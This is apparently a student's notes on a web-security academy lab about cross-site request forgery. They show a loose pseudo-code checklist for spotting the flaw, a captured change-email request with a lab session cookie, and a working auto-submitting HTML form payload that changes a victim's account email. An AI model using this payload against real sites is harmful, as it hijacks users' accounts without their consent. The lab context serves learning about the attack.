
In this lab we learn the basics of CSRF attack 

## Analysis 

To **Find** a CSRF vulnerability we look at the request. 

condition = {
	 1 : "There i no CSRF token",
	 2: "A relevant action مصيبه ممكن اعملها يعني ",
	 3: "NO unexpected parameters"
}

	if(request == condition){
	console.alert("CSRF is coming")
	}


	POST /my-account/change-email HTTP/1.1
	Host: 0a96002703ab175e80b803ac00cc008c.web-security-academy.net
	Cookie: session=4Tq0J2BkQW3rFzgOXheRCjfDyBW5qFlZ
	User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
	Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
	Accept-Language: en-US,en;q=0.5
	Accept-Encoding: gzip, deflate, br
	Content-Type: application/x-www-form-urlencoded
	Content-Length: 22
	Origin: https://0a96002703ab175e80b803ac00cc008c.web-security-academy.net
	Referer: https://0a96002703ab175e80b803ac00cc008c.web-security-academy.net/my-account?id=wiener
	Upgrade-Insecure-Requests: 1
	Sec-Fetch-Dest: document
	Sec-Fetch-Mode: navigate
	Sec-Fetch-Site: same-origin
	Sec-Fetch-User: ?1
	Priority: u=0, i
	Te: trailers
	Connection: keep-alive
	
	email=test%40gmail.com

As we see this request satisfied the condition so now we can start working on our payload 

`<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"> <input type="hidden" name="email" value="anything%40web-security-academy.net"> </form> <script> document.forms[0].submit(); </script>`

this payload is our key for exploitaion now if the payload sent to the user and he opened it the html will render and send the malicious request 

